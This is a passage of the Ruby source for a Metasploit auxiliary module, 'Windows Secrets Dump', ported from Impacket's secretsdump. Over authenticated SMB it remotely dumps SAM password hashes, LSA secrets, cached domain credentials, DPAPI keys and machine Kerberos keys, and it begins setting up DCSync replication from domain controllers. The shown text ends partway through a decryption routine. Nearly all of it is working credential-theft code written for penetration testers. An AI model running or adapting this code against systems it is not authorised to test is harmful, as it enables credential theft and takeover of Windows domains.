##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'ruby_smb/dcerpc/client'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::SMB::Client::Authenticated
  include Msf::Auxiliary::Report
  include Msf::Util::WindowsRegistry
  include Msf::Util::WindowsCryptoHelpers
  include Msf::OptionalSession::SMB

  # Mapping of MS-SAMR encryption keys to IANA Kerberos Parameter values
  #
  # @see RubySMB::Dcerpc::Samr::KERBEROS_TYPE
  # @see Rex::Proto::Kerberos::Crypto::Encryption
  # rubocop:disable Layout/HashAlignment
  SAMR_KERBEROS_TYPE_TO_IANA = {
    1          => Rex::Proto::Kerberos::Crypto::Encryption::DES_CBC_CRC,
    3          => Rex::Proto::Kerberos::Crypto::Encryption::DES_CBC_MD5,
    17         => Rex::Proto::Kerberos::Crypto::Encryption::AES128,
    18         => Rex::Proto::Kerberos::Crypto::Encryption::AES256,
    0xffffff74 => Rex::Proto::Kerberos::Crypto::Encryption::RC4_HMAC
  }.freeze
  # rubocop:enable Layout/HashAlignment

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Windows Secrets Dump',
        'Description' => %q{
          Dumps SAM hashes and LSA secrets (including cached creds) from the
          remote Windows target without executing any agent locally. This is
          done by remotely updating the registry key security descriptor,
          taking advantage of the WriteDACL privileges held by local
          administrators to set temporary read permissions.

          This can be disabled by setting the `INLINE` option to false and the
          module will fallback to the original implementation, which consists
          in saving the registry hives locally on the target
          (%SYSTEMROOT%\Temp\<random>.tmp), downloading the temporary hive
          files and reading the data from it. This temporary files are removed
          when it's done.

          On domain controllers, secrets from Active Directory is extracted
          using [MS-DRDS] DRSGetNCChanges(), replicating the attributes we need
          to get SIDs, NTLM hashes, groups, password history, Kerberos keys and
          other interesting data. Note that the actual `NTDS.dit` file is not
          downloaded. Instead, the Directory Replication Service directly asks
          Active Directory through RPC requests.

          This modules takes care of starting or enabling the Remote Registry
          service if needed. It will restore the service to its original state
          when it's done.

          This is a port of the great Impacket `secretsdump.py` code written by
          Alberto Solino.
        },
        'License' => MSF_LICENSE,
        'Author' => [
          'Alberto Solino', # Original Impacket code
          'Christophe De La Fuente', # MSF module
          'antuache', # Inline technique
          'smashery' # Querying subset of domain accounts
        ],
        'References' => [
          ['URL', 'https://github.com/SecureAuthCorp/impacket/blob/master/examples/secretsdump.py'],
          ['ATT&CK', Mitre::Attack::Technique::T1003_002_SECURITY_ACCOUNT_MANAGER],
          ['ATT&CK', Mitre::Attack::Technique::T1003_004_LSA_SECRETS],
          ['ATT&CK', Mitre::Attack::Technique::T1003_005_CACHED_DOMAIN_CREDENTIALS],
          ['ATT&CK', Mitre::Attack::Technique::T1003_006_DCSYNC],
          ['ATT&CK', Mitre::Attack::Technique::T1021_002_SMB_WINDOWS_ADMIN_SHARES],
          ['ATT&CK', Mitre::Attack::Technique::T1003_003_NTDS]
        ],
        'Notes' => {
          'Reliability' => [],
          'Stability' => [],
          'SideEffects' => [ IOC_IN_LOGS ]
        },
        'Actions' => [
          [ 'ALL', { 'Description' => 'Dump everything' } ],
          [ 'SAM', { 'Description' => 'Dump SAM hashes' } ],
          [ 'CACHE', { 'Description' => 'Dump cached hashes' } ],
          [ 'LSA', { 'Description' => 'Dump LSA secrets' } ],
          [ 'DOMAIN', { 'Description' => 'Dump domain secrets (credentials, password history, Kerberos keys, etc.)' } ]
        ],
        'DefaultAction' => 'ALL'
      )
    )

    register_options(
      [
        Opt::RPORT(445),
        OptBool.new(
          'INLINE',
          [ true, 'Use inline technique to read protected keys from the registry remotely without saving the hives to disk', true ],
          conditions: ['ACTION', 'in', %w[ALL SAM CACHE LSA]]
        ),
        OptEnum.new('KRB_TYPES', [true, 'Which type of accounts to retrieve kerberos details for', 'ALL', ['ALL', 'USERS_ONLY', 'COMPUTERS_ONLY']], conditions: ['ACTION', 'in', %w[ALL DOMAIN]]),
        OptString.new('KRB_USERS', [false, 'Comma-separated list of user accounts or groups to retrieve kerberos details for', ''], conditions: ['ACTION', 'in', %w[ALL DOMAIN]])
      ]
    )

    @service_should_be_stopped = false
    @service_should_be_disabled = false
  end

  def enable_registry
    svc_handle = @svcctl.open_service_w(@scm_handle, 'RemoteRegistry')
    svc_status = @svcctl.query_service_status(svc_handle)
    case svc_status.dw_current_state
    when RubySMB::Dcerpc::Svcctl::SERVICE_RUNNING
      print_status('Service RemoteRegistry is already running')
    when RubySMB::Dcerpc::Svcctl::SERVICE_STOPPED
      print_status('Service RemoteRegistry is in stopped state')
      svc_config = @svcctl.query_service_config(svc_handle)
      if svc_config.dw_start_type == RubySMB::Dcerpc::Svcctl::SERVICE_DISABLED
        print_status('Service RemoteRegistry is disabled, enabling it...')
        @svcctl.change_service_config_w(
          svc_handle,
          start_type: RubySMB::Dcerpc::Svcctl::SERVICE_DEMAND_START
        )
        @service_should_be_disabled = true
      end
      print_status('Starting service...')
      @svcctl.start_service_w(svc_handle)
      @service_should_be_stopped = true
    else
      print_error('Unable to get the service RemoteRegistry state')
    end
  ensure
    @svcctl.close_service_handle(svc_handle) if svc_handle
  end

  def get_boot_key
    print_status('Retrieving target system bootKey')
    root_key_handle = @winreg.open_root_key('HKLM')

    boot_key = ''.b
    ['JD', 'Skew1', 'GBG', 'Data'].each do |key|
      sub_key = "SYSTEM\\CurrentControlSet\\Control\\Lsa\\#{key}"
      vprint_status("Retrieving class info for #{sub_key}")
      subkey_handle = @winreg.open_key(root_key_handle, sub_key)
      query_info_key_response = @winreg.query_info_key(subkey_handle)
      boot_key << query_info_key_response.lp_class.to_s.encode(::Encoding::ASCII_8BIT)
      @winreg.close_key(subkey_handle)
      subkey_handle = nil
    ensure
      @winreg.close_key(subkey_handle) if subkey_handle
    end
    if boot_key.size != 32
      vprint_error("bootKey must be 16-bytes long (hex string of 32 chars), got \"#{boot_key}\" (#{boot_key.size} chars)")
      return ''.b
    end

    transforms = [ 8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7 ]
    boot_key = [boot_key].pack('H*')
    boot_key = transforms.map { |i| boot_key[i] }.join
    print_good("bootKey: 0x#{boot_key.unpack('H*')[0]}") unless boot_key&.empty?
    boot_key
  ensure
    @winreg.close_key(root_key_handle) if root_key_handle
  end

  def check_lm_hash_not_stored
    vprint_status('Checking NoLMHash policy')
    res = @winreg.read_registry_key_value('HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa', 'NoLmHash', bind: false)
    if res == 1
      vprint_status('LMHashes are not being stored')
      @lm_hash_not_stored = true
    else
      vprint_status('LMHashes are being stored')
      @lm_hash_not_stored = false
    end
  rescue RubySMB::Dcerpc::Error::WinregError => e
    vprint_warning("An error occurred when checking NoLMHash policy: #{e}")
  end

  def save_registry_key(hive_name)
    vprint_status("Create #{hive_name} key")
    root_key_handle = @winreg.open_root_key('HKLM')
    new_key_handle = @winreg.create_key(root_key_handle, hive_name)

    file_name = "#{Rex::Text.rand_text_alphanumeric(8)}.tmp"
    vprint_status("Save key to #{file_name}")
    @winreg.save_key(new_key_handle, "..\\Temp\\#{file_name}")
    file_name
  ensure
    @winreg.close_key(new_key_handle) if new_key_handle
    @winreg.close_key(root_key_handle) if root_key_handle
  end

  def retrieve_hive(hive_name)
    file_name = save_registry_key(hive_name)
    tree2 = simple.client.tree_connect("\\\\#{simple.address}\\ADMIN$")
    file = tree2.open_file(filename: "Temp\\#{file_name}", delete: true, read: true)
    file.read
  ensure
    file.delete if file
    file.close if file
    tree2.disconnect! if tree2
  end

  def save_sam
    print_status('Saving remote SAM database')
    retrieve_hive('SAM')
  end

  def save_security
    print_status('Saving remote SECURITY database')
    retrieve_hive('SECURITY')
  end

  def report_creds(
    user, hash, type: :ntlm_hash, jtr_format: '', realm_key: nil, realm_value: nil
  )
    service_data = {
      address: simple.address,
      port: simple.port,
      service_name: 'smb',
      protocol: 'tcp',
      workspace_id: myworkspace_id
    }
    credential_data = {
      module_fullname: fullname,
      origin_type: :service,
      private_data: hash,
      private_type: type,
      jtr_format: jtr_format,
      username: user
    }.merge(service_data)
    credential_data[:realm_key] = realm_key if realm_key
    credential_data[:realm_value] = realm_value if realm_value

    cl = create_credential_and_login(credential_data)
    cl.respond_to?(:core_id) ? cl.core_id : nil
  end

  def report_info(data, type = '')
    report_note(
      host: simple.address,
      port: simple.port,
      proto: 'tcp',
      sname: 'smb',
      type: type,
      data: data,
      update: :unique_data
    )
  end

  def dump_sam_hashes(windows_reg, boot_key)
    print_status('Dumping SAM hashes')
    vprint_status('Calculating HashedBootKey from SAM')
    hboot_key = windows_reg.get_hboot_key(boot_key)
    unless hboot_key.present?
      print_warning('Unable to get hbootKey')
      return
    end
    users = windows_reg.get_user_keys
    users.each do |rid, user|
      user[:hashnt], user[:hashlm] = decrypt_user_key(hboot_key, user[:V], rid)
    end

    print_status('Password hints:')
    hint_count = 0
    users.keys.sort { |a, b| a <=> b }.each do |rid|
      # If we have a hint then print it
      next unless !users[rid][:UserPasswordHint].nil? && !users[rid][:UserPasswordHint].empty?

      hint = "#{users[rid][:Name]}: \"#{users[rid][:UserPasswordHint]}\""
      report_info({ password_hint: hint }, 'user.password_hint')
      print_line(hint)
      hint_count += 1
    end
    print_line('No users with password hints on this system') if hint_count == 0

    print_status('Password hashes (pwdump format - uid:rid:lmhash:nthash:::):')
    users.keys.sort { |a, b| a <=> b }.each do |rid|
      hash = "#{users[rid][:hashlm].unpack('H*')[0]}:#{users[rid][:hashnt].unpack('H*')[0]}"
      unless report_creds(users[rid][:Name], hash)
        vprint_bad("Error when reporting #{users[rid][:Name]} hash")
      end
      print_line("#{users[rid][:Name]}:#{rid}:#{hash}:::")
    end
  end

  def get_lsa_secret_key(windows_reg, boot_key)
    print_status('Decrypting LSA Key')
    lsa_key = windows_reg.lsa_secret_key(boot_key)

    vprint_good("LSA key: #{lsa_key.unpack('H*')[0]}")

    if windows_reg.lsa_vista_style
      vprint_status('Vista or above system')
    else
      vprint_status('XP or below system')
    end

    return lsa_key
  end

  def get_nlkm_secret_key(windows_reg, lsa_key)
    print_status('Decrypting NL$KM')

    windows_reg.nlkm_secret_key(lsa_key)
  end

  def dump_cached_hashes(windows_reg, nlkm_key)
    print_status('Dumping cached hashes')

    cache_infos = windows_reg.cached_infos(nlkm_key)
    if cache_infos.nil? || cache_infos.empty?
      print_warning('No cashed entries.')
      if datastore['INLINE']
        print_warning('This might be expected or you can still try again with the `INLINE` option set to false')
      end
      return
    end

    hashes = ''
    cache_infos.each do |cache_info|
      vprint_status("Looking into #{cache_info.name}")

      next unless cache_info.entry.user_name_length > 0

      vprint_status("Reg entry: #{cache_info.entry.to_hex}")
      vprint_status("Encrypted data: #{cache_info.entry.enc_data.to_hex}")
      vprint_status("IV:  #{cache_info.entry.iv.to_hex}")

      vprint_status("Decrypted data: #{cache_info.data.to_hex}")

      username = cache_info.data.username.encode(::Encoding::UTF_8)
      info = []
      info << "Username: #{username}"
      if cache_info.iteration_count
        info << "Iteration count: #{cache_info.iteration_count} -> real #{cache_info.real_iteration_count}"
      end
      info << "Last login: #{cache_info.entry.last_access.to_time}"
      dns_domain_name = cache_info.data.dns_domain_name.encode(::Encoding::UTF_8)
      info << "DNS Domain Name: #{dns_domain_name}"
      info << "UPN: #{cache_info.data.upn.encode(::Encoding::UTF_8)}"
      info << "Effective Name: #{cache_info.data.effective_name.encode(::Encoding::UTF_8)}"
      info << "Full Name: #{cache_info.data.full_name.encode(::Encoding::UTF_8)}"
      info << "Logon Script: #{cache_info.data.logon_script.encode(::Encoding::UTF_8)}"
      info << "Profile Path: #{cache_info.data.profile_path.encode(::Encoding::UTF_8)}"
      info << "Home Directory: #{cache_info.data.home_directory.encode(::Encoding::UTF_8)}"
      info << "Home Directory Drive: #{cache_info.data.home_directory_drive.encode(::Encoding::UTF_8)}"
      info << "User ID: #{cache_info.entry.user_id}"
      info << "Primary Group ID: #{cache_info.entry.primary_group_id}"
      info << "Additional groups: #{cache_info.data.groups.map(&:relative_id).join(' ')}"
      logon_domain_name = cache_info.data.logon_domain_name.encode(::Encoding::UTF_8)
      info << "Logon domain name: #{logon_domain_name}"

      report_info({ info: info.join('; ') }, 'user.cache_info')
      vprint_line(info.join("\n"))

      credential_opts = {
        type: :nonreplayable_hash,
        realm_key: Metasploit::Model::Realm::Key::ACTIVE_DIRECTORY_DOMAIN,
        realm_value: logon_domain_name
      }
      if windows_reg.lsa_vista_style
        jtr_hash = "$DCC2$#{cache_info.real_iteration_count}##{username}##{cache_info.data.enc_hash.to_hex}:#{dns_domain_name}:#{logon_domain_name}"
      else
        jtr_hash = "M$#{username}##{cache_info.data.enc_hash.to_hex}:#{dns_domain_name}:#{logon_domain_name}"
      end
      credential_opts[:jtr_format] = Metasploit::Framework::Hashes.identify_hash(jtr_hash)
      unless report_creds("#{logon_domain_name}\\#{username}", jtr_hash, **credential_opts)
        vprint_bad("Error when reporting #{logon_domain_name}\\#{username} hash (#{credential_opts[:jtr_format]} format)")
      end
      hashes << "#{logon_domain_name}\\#{username}:#{jtr_hash}\n"
    end

    if hashes.empty?
      print_line('No cached hashes on this system')
    else
      print_status("Hash#{'es' if hashes.lines.size > 1} are in '#{windows_reg.lsa_vista_style ? 'mscash2' : 'mscash'}' format")
      print_line(hashes)
    end
  end

  def get_service_account(service_name)
    return nil unless @svcctl

    vprint_status("Getting #{service_name} service account")
    svc_handle = @svcctl.open_service_w(@scm_handle, service_name)
    svc_config = @svcctl.query_service_config(svc_handle)
    return nil if svc_config.lp_service_start_name == :null

    svc_config.lp_service_start_name.to_s
  rescue RubySMB::Dcerpc::Error::SvcctlError => e
    vprint_warning("An error occurred when getting #{service_name} service account: #{e}")
    return nil
  ensure
    @svcctl.close_service_handle(svc_handle) if svc_handle
  end

  def get_default_login_account
    vprint_status('Getting default login account')
    begin
      username = @winreg.read_registry_key_value(
        'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
        'DefaultUserName',
        bind: false
      )
    rescue RubySMB::Dcerpc::Error::WinregError => e
      vprint_warning("An error occurred when getting the default user name: #{e}")
      return nil
    end
    return nil if username.nil? || username.empty?

    username = username.encode(::Encoding::UTF_8)

    begin
      domain = @winreg.read_registry_key_value(
        'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
        'DefaultDomainName',
        bind: false
      )
    rescue RubySMB::Dcerpc::Error::WinregError => e
      vprint_warning("An error occurred when getting the default domain name: #{e}")
      domain = ''
    end
    username = "#{domain.encode(::Encoding::UTF_8)}\\#{username}" unless domain.nil? || domain.empty?
    username
  end

  # Returns Kerberos salt for the current connection if we have the correct information
  def get_machine_kerberos_salt(host: simple.client&.default_name, domain: simple.client&.dns_domain_name)
    host = host.to_s.strip
    domain = domain.to_s.strip.sub(/\.+\z/, '')
    return ''.b if host.empty? || domain.empty? || domain.start_with?('.')

    "#{domain.upcase}host#{host.downcase}.#{domain.downcase}".b
  end

  # @return [Array[Hash{String => String}]]
  def get_machine_kerberos_keys(raw_secret, _machine_name, host: simple.client&.default_name, domain: simple.client&.dns_domain_name)
    vprint_status('Calculating machine account Kerberos keys')
    # Attempt to create Kerberos keys from machine account (if possible)
    secret = []
    salt = get_machine_kerberos_salt(host: host, domain: domain)
    if salt.empty?
      vprint_error('Unable to get the salt')
      return []
    end

    raw_secret_utf_16le = raw_secret.dup.force_encoding(::Encoding::UTF_16LE)
    raw_secret_utf8 = raw_secret_utf_16le.encode(::Encoding::UTF_8, invalid: :replace).b

    secret << {
      enctype: Rex::Proto::Kerberos::Crypto::Encryption::AES256,
      key: aes256_cts_hmac_sha1_96(raw_secret_utf8, salt),
      salt: salt
    }

    secret << {
      enctype: Rex::Proto::Kerberos::Crypto::Encryption::AES128,
      key: aes128_cts_hmac_sha1_96(raw_secret_utf8, salt),
      salt: salt
    }

    secret << {
      enctype: Rex::Proto::Kerberos::Crypto::Encryption::DES_CBC_MD5,
      key: des_cbc_md5(raw_secret_utf8, salt),
      salt: salt
    }

    secret << {
      enctype: Rex::Proto::Kerberos::Crypto::Encryption::RC4_HMAC,
      key: OpenSSL::Digest::MD4.digest(raw_secret),
      salt: nil
    }

    secret
  end

  def print_secret(name, secret_item)
    if secret_item.nil? || secret_item.empty?
      vprint_status("Discarding secret #{name}, NULL Data")
      return
    end

    if secret_item.start_with?("\x00\x00".b)
      vprint_status("Discarding secret #{name}, all zeros")
      return
    end

    upper_name = name.upcase
    print_line(name.to_s)

    secret = ''
    if upper_name.start_with?('_SC_')
      # Service name, a password might be there
      # We have to get the account the service runs under
      account = get_service_account(name[4..])
      if account
        secret = "#{account.encode(::Encoding::UTF_8)}:"
      else
        secret = '(Unknown User): '
      end
      secret << secret_item
    elsif upper_name.start_with?('DEFAULTPASSWORD')
      # We have to get the account this password is for
      account = get_default_login_account || '(Unknown User)'
      password = secret_item.dup.force_encoding(::Encoding::UTF_16LE).encode(::Encoding::UTF_8)
      unless report_creds(account, password, type: :password)
        vprint_bad("Error when reporting #{account} default password")
      end
      secret << "#{account}: #{password}"
    elsif upper_name.start_with?('ASPNET_WP_PASSWORD')
      secret = "ASPNET: #{secret_item}"
    elsif upper_name.start_with?('DPAPI_SYSTEM')
      # Decode the DPAPI Secrets
      machine_key = secret_item[4, 20]
      user_key = secret_item[24, 20]
      report_info({ machine_key: machine_key.unpack('H*')[0] }, 'dpapi.machine_key')
      report_info({ user_key: user_key.unpack('H*')[0] }, 'dpapi.user_key')
      secret = "dpapi_machinekey: 0x#{machine_key.unpack('H*')[0]}\ndpapi_userkey: 0x#{user_key.unpack('H*')[0]}"
    elsif upper_name.start_with?('$MACHINE.ACC')
      md4 = OpenSSL::Digest::MD4.digest(secret_item)
      machine, domain, dns_domain_name = get_machine_name_and_domain_info
      print_name = "#{domain}\\#{machine}$"
      ntlm_hash = "#{Net::NTLM.lm_hash('').unpack('H*')[0]}:#{md4.unpack('H*')[0]}"
      secret_ary = ["#{print_name}:#{ntlm_hash}:::"]
      credential_opts = {}
      if machine.present? && dns_domain_name.present?
        credential_opts[:realm_key] = Metasploit::Model::Realm::Key::ACTIVE_DIRECTORY_DOMAIN
        credential_opts[:realm_value] = dns_domain_name
      end
      unless report_creds(print_name, ntlm_hash, **credential_opts)
        vprint_bad("Error when reporting #{print_name} NTLM hash")
      end

      raw_passwd = secret_item.unpack('H*')[0]
      credential_opts[:type] = :password
      unless report_creds(print_name, raw_passwd, **credential_opts)
        vprint_bad("Error when reporting #{print_name} raw password hash")
      end
      secret = "#{print_name}:plain_password_hex:#{raw_passwd}\n"

      machine_kerberos_keys = get_machine_kerberos_keys(
        secret_item,
        print_name,
        host: machine,
        domain: dns_domain_name
      )
      if machine_kerberos_keys.empty?
        vprint_status('Could not calculate machine account Kerberos keys')
      else
        credential_opts[:type] = :krb_enc_key
        machine_kerberos_keys.each do |key|
          key_data = Metasploit::Credential::KrbEncKey.build_data(**key)
          unless report_creds(print_name, key_data, **credential_opts)
            vprint_bad("Error when reporting #{print_name} machine kerberos key #{krb_enc_key_to_s(key)}")
          end
        end
      end

      secret << machine_kerberos_keys.map { |key| "#{print_name}:#{krb_enc_key_to_s(key)}" }.concat(secret_ary).join("\n")
    end

    if secret.empty?
      print_line(Rex::Text.to_hex_dump(secret_item).strip)
      print_line("Hex string: #{secret_item.unpack('H*')[0]}")
    else
      print_line(secret)
    end
    print_line
  end

  def dump_lsa_secrets(windows_reg, lsa_key)
    print_status('Dumping LSA Secrets')

    lsa_secrets = windows_reg.lsa_secrets(lsa_key)
    if lsa_secrets.empty?
      print_warning('No LSA secrets to dump')
      if datastore['INLINE']
        print_warning('This might be expected or you can still try again with the `INLINE` option set to false')
      end
    end
    lsa_secrets.each do |key, secret|
      print_secret(key, secret)
    end
  end

  def decode_ndr_string(value)
    return nil if value.nil?
    return nil if value.respond_to?(:is_null_ptr?) && value.is_null_ptr?

    str = value.to_s.encode(::Encoding::UTF_8).strip
    str.empty? ? nil : str
  end

  def match_lsa_dns_domain(info, expected_domain)
    dns_domain = info[:dns_domain_name]
    return nil if dns_domain.blank?

    lsa_domain = info[:name]
    if expected_domain.present? && lsa_domain.present? && !lsa_domain.casecmp?(expected_domain.strip)
      vprint_warning(
        "LSARPC DNS domain '#{dns_domain}' belongs to NetBIOS domain '#{lsa_domain}', " \
        "expected '#{expected_domain.strip}'; ignoring mismatched DNS domain"
      )
      return nil
    end

    dns_domain
  end

  def get_machine_dns_domain_name(expected_domain: nil)
    client_dns_domain = simple.client&.dns_domain_name
    return client_dns_domain unless client_dns_domain.blank?
    return match_lsa_dns_domain(@machine_dns_domain_info, expected_domain) if defined?(@machine_dns_domain_info)

    dns_info_hash = { name: nil, dns_domain_name: nil }
    rpc_failed = false
    lsarpc = nil
    policy_handle = nil
    begin
      vprint_status('Getting DNS Domain Info')
      endpoint = RubySMB::Dcerpc::Lsarpc
      lsarpc = @tree.open_file(filename: 'lsarpc', write: true, read: true)
      lsarpc.bind(endpoint: endpoint)
      policy_handle = lsarpc.lsar_open_policy2(
        system_name: simple.peerhost,
        object_attributes: {
          security_quality_of_service: {
            impersonation_level: endpoint::SECURITY_IMPERSONATION,
            security_context_tracking_mode: endpoint::SECURITY_CONTEXT_CONTINUOUS_UPDATES
          }
        },
        access_mask: endpoint::MAXIMUM_ALLOWED
      )
      policy_info = lsarpc.lsar_query_information_policy(
        policy_handle: policy_handle,
        information_class: endpoint::POLICY_DNS_DOMAIN_INFORMATION
      )
      is_dns_info_class = policy_info &&
                          !(policy_info.respond_to?(:is_null_ptr?) && policy_info.is_null_ptr?) &&
                          policy_info[:policy_information_class] == endpoint::POLICY_DNS_DOMAIN_INFORMATION
      dns_info = is_dns_info_class ? policy_info[:policy_information] : nil
      if dns_info && !(dns_info.respond_to?(:is_null_ptr?) && dns_info.is_null_ptr?)
        dns_info_hash[:name] = decode_ndr_string(dns_info[:name])
        dns_info_hash[:dns_domain_name] = decode_ndr_string(dns_info[:dns_domain_name])
      end
    rescue RubySMB::Error::RubySMBError => e
      rpc_failed = true
      print_warning("Error when connecting to 'lsarpc' interface ([#{e.class}] #{e}).")
    ensure
      begin
        lsarpc.lsar_close_handle(policy_handle: policy_handle) if lsarpc && policy_handle
      rescue RubySMB::Error::RubySMBError => e
        vprint_warning("Error closing 'lsarpc' policy handle ([#{e.class}] #{e}).")
      end
      close_pipe(lsarpc, 'lsarpc')
    end

    @machine_dns_domain_info = dns_info_hash unless rpc_failed
    match_lsa_dns_domain(dns_info_hash, expected_domain)
  end

  def close_pipe(pipe, name)
    return unless pipe

    connected = begin
      pipe.is_connected?
    rescue RubySMB::Error::RubySMBError => e
      vprint_warning("Error checking '#{name}' pipe state ([#{e.class}] #{e}).")
      true
    end
    pipe.close if connected
  rescue RubySMB::Error::RubySMBError => e
    vprint_warning("Error closing '#{name}' pipe ([#{e.class}] #{e}).")
  end

  def get_machine_name_and_domain_info
    if simple.client&.default_name.blank? || simple.client&.default_domain.blank?
      wkssvc = nil
      computer_name = nil
      domain_name = nil
      begin
        vprint_status('Getting Server Info')
        wkssvc = @tree.open_file(filename: 'wkssvc', write: true, read: true)

        vprint_status('Binding to \\wkssvc...')
        wkssvc.bind(endpoint: RubySMB::Dcerpc::Wkssvc)
        vprint_status('Bound to \\wkssvc')

        info = wkssvc.netr_wksta_get_info
        if info && !(info.respond_to?(:is_null_ptr?) && info.is_null_ptr?)
          computer_name = decode_ndr_string(info[:wki100_computername])
          domain_name = decode_ndr_string(info[:wki100_langroup])
        end
      rescue RubySMB::Error::RubySMBError => e
        print_error("Error when connecting to 'wkssvc' interface ([#{e.class}] #{e}).")
        fallback_domain = simple.client&.default_domain
        return [simple.client&.default_name, fallback_domain, get_machine_dns_domain_name(expected_domain: fallback_domain)]
      ensure
        close_pipe(wkssvc, 'wkssvc')
      end
      machine = computer_name || simple.client&.default_name
      domain = domain_name || simple.client&.default_domain
      return [machine, domain, get_machine_dns_domain_name(expected_domain: domain)]
    end
    [
      simple.client.default_name,
      simple.client.default_domain,
      simple.client.dns_domain_name.presence || get_machine_dns_domain_name(expected_domain: simple.client.default_domain)
    ]
  end

  def connect_samr(domain_name)
    vprint_status('Connecting to Security Account Manager (SAM) Remote Protocol')
    @samr = @tree.open_file(filename: 'samr', write: true, read: true)

    vprint_status('Binding to \\samr...')
    @samr.bind(endpoint: RubySMB::Dcerpc::Samr)
    vprint_good('Bound to \\samr')

    @server_handle = @samr.samr_connect
    @domain_sid = @samr.samr_lookup_domain(server_handle: @server_handle, name: domain_name)
    @domain_handle = @samr.samr_open_domain(server_handle: @server_handle, domain_id: @domain_sid)

    builtin_domain_sid = @samr.samr_lookup_domain(server_handle: @server_handle, name: 'Builtin')
    @builtin_domain_handle = @samr.samr_open_domain(server_handle: @server_handle, domain_id: builtin_domain_sid)
  end

  def get_domain_users
    user_uac = RubySMB::Dcerpc::Samr::USER_NORMAL_ACCOUNT
    computer_uac = RubySMB::Dcerpc::Samr::USER_WORKSTATION_TRUST_ACCOUNT | RubySMB::Dcerpc::Samr::USER_SERVER_TRUST_ACCOUNT | RubySMB::Dcerpc::Samr::USER_INTERDOMAIN_TRUST_ACCOUNT
    all_uac = user_uac | computer_uac
    uac = {
      'ALL' => all_uac,
      'USERS_ONLY' => user_uac,
      'COMPUTERS_ONLY' => computer_uac
    }[datastore['KRB_TYPES']]
    users = @samr.samr_enumerate_users_in_domain(domain_handle: @domain_handle, user_account_control: uac)
    vprint_status("Obtained #{users.length} domain users, fetching the SID for each...")
    progress_interval = 250
    nb_digits = (Math.log10(users.length) + 1).floor
    users = users.each_with_index.map do |(rid, name), index|
      if index % progress_interval == 0
        percent = format('%.2f', index / users.length.to_f * 100).rjust(5)
        print_status("SID enumeration progress - #{index.to_s.rjust(nb_digits)} / #{users.length} (#{percent}%)")
      end
      sid = @samr.samr_rid_to_sid(object_handle: @domain_handle, rid: rid)
      [sid.to_s, name.to_s]
    end
    print_status("SID enumeration progress - #{users.length} / #{users.length} (  100%)")
    users
  rescue RubySMB::Error::RubySMBError => e
    print_error("Error when enumerating domain users ([#{e.class}] #{e}).")
    return
  end

  def get_user_groups(sid)
    user_handle = nil
    rid = sid.split('-').last.to_i

    user_handle = @samr.samr_open_user(domain_handle: @domain_handle, user_id: rid)
    groups = @samr.samr_get_group_for_user(user_handle: user_handle)
    groups = groups.map do |group|
      RubySMB::Dcerpc::Samr::RpcSid.new("#{@domain_sid}-#{group.relative_id.to_i}")
    end

    alias_groups = @samr.samr_get_alias_membership(domain_handle: @domain_handle, sids: groups + [sid])
    alias_groups = alias_groups.map do |group|
      RubySMB::Dcerpc::Samr::RpcSid.new("#{@domain_sid}-#{group}")
    end

    builtin_alias_groups = @samr.samr_get_alias_membership(domain_handle: @builtin_domain_handle, sids: groups + [sid])
    builtin_alias_groups = builtin_alias_groups.map do |group|
      RubySMB::Dcerpc::Samr::RpcSid.new("#{@domain_sid}-#{group}")
    end
    groups + alias_groups + builtin_alias_groups
  ensure
    @samr.close_handle(user_handle) if user_handle
  end

  def connect_drs
    dcerpc_client = RubySMB::Dcerpc::Client.new(
      simple.address,
      RubySMB::Dcerpc::Drsr,
      username: datastore['SMBUser'],
      password: datastore['SMBPass']
    )

    auth_type = RubySMB::Dcerpc::RPC_C_AUTHN_WINNT
    if datastore['SMB::Auth'] == Msf::Exploit::Remote::AuthOption::KERBEROS
      fail_with(Msf::Exploit::Failure::BadConfig, 'The Smb::Rhostname option is required when using Kerberos authentication.') if datastore['Smb::Rhostname'].blank?
      fail_with(Msf::Exploit::Failure::BadConfig, 'The SMBDomain option is required when using Kerberos authentication.') if datastore['SMBDomain'].blank?
      fail_with(Msf::Exploit::Failure::BadConfig, 'The DomainControllerRhost is required when using Kerberos authentication.') if datastore['DomainControllerRhost'].blank?
      offered_etypes = Msf::Exploit::Remote::AuthOption.as_default_offered_etypes(datastore['Smb::KrbOfferedEncryptionTypes'])
      fail_with(Msf::Exploit::Failure::BadConfig, 'At least one encryption type is required when using Kerberos authentication.') if offered_etypes.empty?

      kerberos_authenticator = Msf::Exploit::Remote::Kerberos::ServiceAuthenticator::LDAP.new(
        host: datastore['DomainControllerRhost'],
        hostname: datastore['Smb::Rhostname'],
        proxies: datastore['Proxies'],
        realm: datastore['SMBDomain'],
        username: datastore['SMBUser'],
        password: datastore['SMBPass'],
        framework: framework,
        framework_module: self,
        cache_file: datastore['Smb::Krb5Ccname'].blank? ? nil : datastore['Smb::Krb5Ccname'],
        mutual_auth: true,
        dce_style: true,
        use_gss_checksum: true,
        ticket_storage: kerberos_ticket_storage,
        offered_etypes: offered_etypes
      )

      dcerpc_client.extend(Msf::Exploit::Remote::DCERPC::KerberosAuthentication)
      dcerpc_client.kerberos_authenticator = kerberos_authenticator
      auth_type = RubySMB::Dcerpc::RPC_C_AUTHN_GSS_NEGOTIATE
    end

    dcerpc_client.connect
    vprint_status('Binding to DRSR...')
    dcerpc_client.bind(
      endpoint: RubySMB::Dcerpc::Drsr,
      auth_level: RubySMB::Dcerpc::RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
      auth_type: auth_type
    )
    vprint_status('Bound to DRSR')

    dcerpc_client
  rescue RubySMB::Dcerpc::Error::DcerpcError, ArgumentError => e
    print_error("Unable to bind to the directory replication remote service (DRS): #{e}")
    return
  end

  def decrypt_supplemental_info(dcerpc_client, result, attribute_value)
    result[:kerberos_keys] = []
    result[:clear_text_passwords] = {}
    plain_text = dcerpc_client.decrypt_attribute_value(attribute_value)
    user_properties = RubySMB::Dcerpc::Samr::UserProperties.read(plain_text)
    user_properties.user_properties.each do |user_property|
      case user_property.property_name.encode('utf-8')
      when 'Primary:Kerberos-Newer-Keys'
        value = user_property.property_value
